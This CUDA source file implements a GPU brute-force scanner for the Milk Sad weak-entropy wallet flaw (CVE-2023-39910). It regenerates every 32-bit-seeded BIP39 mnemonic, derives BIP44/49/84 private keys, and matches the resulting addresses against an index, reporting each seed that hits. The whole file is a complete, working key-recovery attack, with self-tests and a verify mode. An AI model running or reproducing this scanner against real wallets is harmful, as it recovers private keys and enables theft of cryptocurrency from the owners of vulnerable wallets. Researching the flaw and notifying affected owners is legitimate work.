// CUDA scanner for the Milk Sad BIP39 keyspace (CVE-2023-39910).
//
// This is the path the ~$900k of real thefts came from: `bx seed` produced 32
// entropy bytes from a 32-bit-seeded std::mt19937, `bx mnemonic-new` turned
// them into a 24-word BIP39 mnemonic, and wallets restored from that mnemonic.
//
//   seed_u32 -> mt19937 -> 32B entropy -> 24 words
//            -> PBKDF2-HMAC-SHA512(mnemonic, "mnemonic", 2048) -> 64B BIP32 seed
//            -> m/{44',49',84'}/0'/0'/0/0
//
// Each derived key is checked as P2PKH, P2WPKH and P2SH-P2WPKH, which covers
// BIP44, BIP84 and BIP49 respectively for that purpose. Semantics match
// weak_entropy_wallet.milksad_addresses; --verify reproduces its seed 0 output.
//
// Build:  nvcc -O3 -arch=sm_120 -o milksad_bip39_cuda milksad_bip39_cuda.cu

#include "secp256k1_cuda.cuh"
#include "sha512_cuda.cuh"
#include "mt19937_32.cuh"

#define WORD_STRIDE 9  // longest BIP39 English word is 8 chars, plus a length byte

// mnemonic = 24 words joined by single spaces; 24*8 + 23 = 215 bytes worst case.
#define MNEMONIC_MAX 216

__device__ __forceinline__ uint32_t mnemonic_from_entropy(const uint8_t entropy[32],
                                                          const uint8_t *__restrict__ words,
                                                          uint8_t out[MNEMONIC_MAX]) {
  uint8_t digest[32];
  sha256(entropy, 32, digest);
  // 256 entropy bits + 8 checksum bits = 24 groups of 11.
  uint32_t len = 0;
  for (int i = 0; i < 24; i++) {
    uint32_t bit = (uint32_t)i * 11;
    uint32_t idx = 0;
    for (int b = 0; b < 11; b++) {
      uint32_t p = bit + b;
      uint8_t byte = p < 256 ? entropy[p >> 3] : digest[0];
      uint32_t shift = p < 256 ? (7 - (p & 7)) : (7 - ((p - 256) & 7));
      idx = (idx << 1) | ((byte >> shift) & 1);
    }
    const uint8_t *w = words + (size_t)idx * WORD_STRIDE;
    uint8_t wlen = w[0];
    if (i) out[len++] = ' ';
    for (uint8_t c = 0; c < wlen; c++) out[len++] = w[1 + c];
  }
  return len;
}

// CKDpriv. `hardened` selects the 0x00||k form over the serP(K) form.
__device__ __forceinline__ bool ckd_priv(uint8_t key[32], uint8_t chain[32], uint32_t index, bool hardened,
                                         const affine *__restrict__ tbl) {
  uint8_t data[37];
  if (hardened) {
    data[0] = 0;
    for (int i = 0; i < 32; i++) data[1 + i] = key[i];
  } else {
    if (!pubkey_compressed(key, tbl, data)) return false;
  }
  uint32_t i = hardened ? (index | 0x80000000u) : index;
  for (int b = 0; b < 4; b++) data[33 + b] = (uint8_t)(i >> (24 - 8 * b));

  uint8_t out[64];
  hmac_sha512(chain, 32, data, 37, out);
  if (!key_in_range(out)) return false;  // IL >= n: BIP32 says skip this index
  add_mod_n(key, out);
  for (int b = 0; b < 32; b++) chain[b] = out[32 + b];
  uint8_t nonzero = 0;
  for (int b = 0; b < 32; b++) nonzero |= key[b];
  return nonzero != 0;
}

// Derives m/purpose'/0'/0'/0/0 from a BIP32 seed.
__device__ __forceinline__ bool derive_account_key(const uint8_t bseed[64], uint32_t purpose,
                                                   const affine *__restrict__ tbl, uint8_t key[32]) {
  static const uint8_t BITCOIN_SEED[12] = {'B', 'i', 't', 'c', 'o', 'i', 'n', ' ', 's', 'e', 'e', 'd'};
  uint8_t master[64];
  hmac_sha512(BITCOIN_SEED, 12, bseed, 64, master);
  if (!key_in_range(master)) return false;
  uint8_t chain[32];
  for (int i = 0; i < 32; i++) key[i] = master[i];
  for (int i = 0; i < 32; i++) chain[i] = master[32 + i];
  if (!ckd_priv(key, chain, purpose, true, tbl)) return false;
  if (!ckd_priv(key, chain, 0, true, tbl)) return false;
  if (!ckd_priv(key, chain, 0, true, tbl)) return false;
  if (!ckd_priv(key, chain, 0, false, tbl)) return false;
  if (!ckd_priv(key, chain, 0, false, tbl)) return false;
  return true;
}

__global__ void bip39_kernel(uint32_t start, uint32_t count, uint32_t variant_mask,
                             const uint8_t *__restrict__ words, const affine *__restrict__ tbl,
                             const uint32_t *__restrict__ bloom, uint64_t bloom_mask,
                             const uint8_t *__restrict__ records, uint64_t record_count, Hit *hits,
                             uint32_t *hit_count, uint32_t hit_capacity) {
  uint32_t idx = blockIdx.x * blockDim.x + threadIdx.x;
  if (idx >= count) return;
  uint32_t seed = start + idx;

  uint8_t entropy[32];
  if (!milksad_entropy(seed, entropy)) return;

  uint8_t mnemonic[MNEMONIC_MAX];
  uint32_t mlen = mnemonic_from_entropy(entropy, words, mnemonic);

  static const uint8_t SALT[8] = {'m', 'n', 'e', 'm', 'o', 'n', 'i', 'c'};
  uint8_t bseed[64];
  pbkdf2_hmac_sha512_64(mnemonic, mlen, SALT, 8, 2048, bseed);

  const uint32_t purposes[3] = {44, 49, 84};
  for (int p = 0; p < 3; p++) {
    uint8_t key[32];
    if (!derive_account_key(bseed, purposes[p], tbl, key)) continue;
    check_key(key, seed, variant_mask, tbl, bloom, bloom_mask, records, record_count, hits, hit_count,
              hit_capacity);
  }
}

// Hashes fixed inputs with known digests so a SHA-512/PBKDF2 regression is
// caught at the primitive rather than showing up as a silent zero-hit sweep.
__global__ void sha512_selftest_kernel(uint8_t *out) {
  const uint8_t abc[3] = {'a', 'b', 'c'};
  sha512(abc, 3, out);
  hmac_sha512(abc, 3, abc, 3, out + 64);
  // A 200-byte password exercises the RFC 2104 long-key rule.
  uint8_t longpw[200];
  for (int i = 0; i < 200; i++) longpw[i] = (uint8_t)('a' + (i % 26));
  const uint8_t salt[4] = {'s', 'a', 'l', 't'};
  pbkdf2_hmac_sha512_64(longpw, 200, salt, 4, 2048, out + 128);
}

static int sha512_selftest() {
  static const char *EXPECT[3] = {
      "ddaf35a193617abacc417349ae20413112e6fa4e89a97ea20a9eeee64b55d39a"
      "2192992a274fc1a836ba3c23a3feebbd454d4423643ce80e2a9ac94fa54ca49f",
      "1a97e05c35e6727690dfdf2e8079b34fefabf15236abc9170dccdcf5623e4c5c"
      "e72a446842bd7607186c9e3f21c0a0edf6ab6c5ec8304a1f969c20c1455e9b7c",
      "af1457af3b26ed761b1fd5a4530dabbddaa3df26f02cd80c6acdb4dbb54536b4"
      "07c6f5efe7db0a574f1fa358db2dfb2ab18801ce5790fcaf8365d5eb18067619"};
  const char *labels[3] = {"sha512(\"abc\")", "hmac_sha512(\"abc\",\"abc\")",
                           "pbkdf2_hmac_sha512(200-byte pw, \"salt\", 2048)"};
  uint8_t *d_out = nullptr;
  cuda_check(cudaMalloc(&d_out, 192), "malloc selftest");
  sha512_selftest_kernel<<<1, 1>>>(d_out);
  cuda_check(cudaDeviceSynchronize(), "selftest sync");
  uint8_t host[192];
  cuda_check(cudaMemcpy(host, d_out, 192, cudaMemcpyDeviceToHost), "copy selftest");
  int failures = 0;
  for (int i = 0; i < 3; i++) {
    std::string got = hex_of(host + i * 64, 64);
    bool known = EXPECT[i][0] != '\0';
    bool ok = !known || got == EXPECT[i];
    if (!ok) failures++;
    printf("%-46s %s%s\n", labels[i], got.c_str(), known ? (ok ? "  OK" : "  MISMATCH") : "");
  }
  cudaFree(d_out);
  return failures;
}

// ------------------------------------------------------------------- host ----

// Packs assets/bip39_english.txt into the 2048 x WORD_STRIDE device layout.
static bool load_wordlist(const char *path, std::vector<uint8_t> &packed) {
  FILE *f = fopen(path, "r");
  if (!f) {
    fprintf(stderr, "cannot open wordlist %s\n", path);
    return false;
  }
  packed.assign(2048 * WORD_STRIDE, 0);
  char line[64];
  int n = 0;
  while (n < 2048 && fgets(line, sizeof line, f)) {
    size_t len = strcspn(line, " \t\r\n");
    if (!len) continue;
    if (len > WORD_STRIDE - 1) {
      fprintf(stderr, "word '%.*s' longer than %d bytes\n", (int)len, line, WORD_STRIDE - 1);
      fclose(f);
      return false;
    }
    packed[n * WORD_STRIDE] = (uint8_t)len;
    memcpy(&packed[n * WORD_STRIDE + 1], line, len);
    n++;
  }
  fclose(f);
  if (n != 2048) {
    fprintf(stderr, "wordlist has %d entries, expected 2048\n", n);
    return false;
  }
  return true;
}

// Runs the kernel over three seeds and prints the addresses, so the output can
// be diffed against weak_entropy_wallet.milksad_addresses.
__global__ void verify_kernel(const uint8_t *__restrict__ words, const affine *__restrict__ tbl,
                              uint8_t *out_h160, uint8_t *out_mnemonic, uint32_t *out_mlen,
                              uint8_t *out_bseed, uint8_t *out_entropy) {
  uint32_t seed = blockIdx.x * blockDim.x + threadIdx.x;
  uint8_t entropy[32];
  if (!milksad_entropy(seed, entropy)) return;
  for (int i = 0; i < 32; i++) out_entropy[seed * 32 + i] = entropy[i];
  uint8_t mnemonic[MNEMONIC_MAX];
  uint32_t mlen = mnemonic_from_entropy(entropy, words, mnemonic);
  out_mlen[seed] = mlen;
  for (uint32_t i = 0; i < mlen; i++) out_mnemonic[seed * MNEMONIC_MAX + i] = mnemonic[i];

  static const uint8_t SALT[8] = {'m', 'n', 'e', 'm', 'o', 'n', 'i', 'c'};
  uint8_t bseed[64];
  pbkdf2_hmac_sha512_64(mnemonic, mlen, SALT, 8, 2048, bseed);
  for (int i = 0; i < 64; i++) out_bseed[seed * 64 + i] = bseed[i];

  const uint32_t purposes[3] = {44, 49, 84};
  for (int p = 0; p < 3; p++) {
    uint8_t key[32];
    uint8_t *dst = out_h160 + (seed * 3 + p) * 20;
    if (!derive_account_key(bseed, purposes[p], tbl, key)) continue;
    uint8_t comp[33];
    if (!pubkey_compressed(key, tbl, comp)) continue;
    uint8_t ch[20];
    hash160(comp, 33, ch);
    if (p == 1) {
      uint8_t redeem[22] = {0x00, 0x14};
      for (int i = 0; i < 20; i++) redeem[2 + i] = ch[i];
      hash160(redeem, 22, dst);
    } else {
      for (int i = 0; i < 20; i++) dst[i] = ch[i];
    }
  }
}

int main(int argc, char **argv) {
  const char *wordlist_path = arg_value(argc, argv, "--wordlist");
  if (!wordlist_path) wordlist_path = "assets/bip39_english.txt";
  std::vector<uint8_t> packed;
  if (!load_wordlist(wordlist_path, packed)) return 1;

  std::vector<affine> tbl = build_table();
  uint8_t *d_words = nullptr;
  cuda_check(cudaMalloc(&d_words, packed.size()), "malloc words");
  cuda_check(cudaMemcpy(d_words, packed.data(), packed.size(), cudaMemcpyHostToDevice), "copy words");

  if (arg_flag(argc, argv, "--selftest")) return sha512_selftest();

  if (arg_flag(argc, argv, "--verify")) {
    const uint32_t n = 3;
    affine *d_tbl = nullptr;
    cuda_check(cudaMalloc(&d_tbl, tbl.size() * sizeof(affine)), "malloc tbl");
    cuda_check(cudaMemcpy(d_tbl, tbl.data(), tbl.size() * sizeof(affine), cudaMemcpyHostToDevice), "copy tbl");
    uint8_t *d_h160 = nullptr, *d_mn = nullptr;
    uint32_t *d_mlen = nullptr;
    cuda_check(cudaMalloc(&d_h160, n * 3 * 20), "malloc h160");
    cuda_check(cudaMemset(d_h160, 0, n * 3 * 20), "memset h160");
    cuda_check(cudaMalloc(&d_mn, n * MNEMONIC_MAX), "malloc mn");
    cuda_check(cudaMalloc(&d_mlen, n * sizeof(uint32_t)), "malloc mlen");
    uint8_t *d_bseed = nullptr;
    cuda_check(cudaMalloc(&d_bseed, n * 64), "malloc bseed");
    uint8_t *d_entropy = nullptr;
    cuda_check(cudaMalloc(&d_entropy, n * 32), "malloc entropy");
    verify_kernel<<<1, n>>>(d_words, d_tbl, d_h160, d_mn, d_mlen, d_bseed, d_entropy);
    cuda_check(cudaDeviceSynchronize(), "verify sync");
    std::vector<uint8_t> h160(n * 3 * 20), mn(n * MNEMONIC_MAX), bseed(n * 64), entropy(n * 32);
    std::vector<uint32_t> mlen(n);
    cuda_check(cudaMemcpy(h160.data(), d_h160, h160.size(), cudaMemcpyDeviceToHost), "copy h160");
    cuda_check(cudaMemcpy(mn.data(), d_mn, mn.size(), cudaMemcpyDeviceToHost), "copy mn");
    cuda_check(cudaMemcpy(mlen.data(), d_mlen, n * sizeof(uint32_t), cudaMemcpyDeviceToHost), "copy mlen");
    cuda_check(cudaMemcpy(bseed.data(), d_bseed, bseed.size(), cudaMemcpyDeviceToHost), "copy bseed");
    cuda_check(cudaMemcpy(entropy.data(), d_entropy, entropy.size(), cudaMemcpyDeviceToHost), "copy entropy");
    for (uint32_t s = 0; s < n; s++) {
      std::string m((const char *)&mn[s * MNEMONIC_MAX], mlen[s]);
      printf("seed=%u mnemonic=\"%s\"\n", s, m.c_str());
      printf("  %-22s %s\n", "entropy", hex_of(&entropy[s * 32], 32).c_str());
      printf("  %-22s %s\n", "bip32_seed", hex_of(&bseed[s * 64], 64).c_str());
      const char *labels[3] = {"bip44_p2pkh", "bip49_p2sh", "bip84_p2wpkh_hash160"};
      for (int p = 0; p < 3; p++) {
        const uint8_t *h = &h160[(s * 3 + p) * 20];
        if (p == 1)
          printf("  %-22s %s  (%s)\n", labels[p], base58check(5, h).c_str(), hex_of(h, 20).c_str());
        else
          printf("  %-22s %s  (%s)\n", labels[p], p == 0 ? base58check(0, h).c_str() : "-",
                 hex_of(h, 20).c_str());
      }
    }
    return 0;
  }

  const char *index_path = arg_value(argc, argv, "--index");
  if (!index_path) {
    fprintf(stderr,
            "usage: milksad_bip39_cuda --index PATH [--wordlist PATH] [--start N] [--count N]\n"
            "                          [--variants comp,uncomp,p2sh] [--out PATH] [--block N] [--verify]\n");
    return 1;
  }

  uint64_t start = arg_value(argc, argv, "--start") ? strtoull(arg_value(argc, argv, "--start"), nullptr, 10) : 0;
  uint64_t count =
      arg_value(argc, argv, "--count") ? strtoull(arg_value(argc, argv, "--count"), nullptr, 10) : (1ULL << 32);
  if (start + count > (1ULL << 32)) count = (1ULL << 32) - start;

  uint32_t variant_mask = 7;
  if (const char *v = arg_value(argc, argv, "--variants"))
    if (!parse_variants(v, &variant_mask)) return 1;

  ScanIndex index;
  if (!index.load(index_path, tbl)) return 1;

  FILE *out = nullptr;
  if (const char *p = arg_value(argc, argv, "--out")) {
    out = fopen(p, "a");
    if (!out) {
      fprintf(stderr, "cannot open %s for append\n", p);
      return 1;
    }
  }

  const uint32_t threads = 128;
  uint64_t chunk =
      arg_value(argc, argv, "--block") ? strtoull(arg_value(argc, argv, "--block"), nullptr, 10) : (1ULL << 20);
  uint32_t reported = 0;
  cudaEvent_t t0, t1;
  cudaEventCreate(&t0);
  cudaEventCreate(&t1);
  cudaEventRecord(t0);

  for (uint64_t done = 0; done < count; done += chunk) {
    uint32_t n = (uint32_t)std::min<uint64_t>(chunk, count - done);
    uint32_t blocks = (n + threads - 1) / threads;
    bip39_kernel<<<blocks, threads>>>((uint32_t)(start + done), n, variant_mask, d_words, index.d_tbl,
                                      index.d_bloom, index.bloom_mask, index.d_records, index.record_count,
                                      index.d_hits, index.d_hit_count, ScanIndex::hit_capacity);
    cuda_check(cudaGetLastError(), "kernel launch");
    cuda_check(cudaDeviceSynchronize(), "kernel sync");
    reported = index.drain(reported, out, "seed", false);

    float ms = 0;
    cudaEventRecord(t1);
    cudaEventSynchronize(t1);
    cudaEventElapsedTime(&ms, t0, t1);
    double rate = (double)(done + n) / (ms / 1000.0);
    fprintf(stderr, "progress seeds=%llu/%llu rate=%.1f seeds/s eta=%.1f h hits=%u\n",
            (unsigned long long)(done + n), (unsigned long long)count, rate,
            (double)(count - done - n) / rate / 3600.0, reported);
  }

  if (out) fclose(out);
  cudaFree(d_words);
  index.free_device();
  return 0;
}
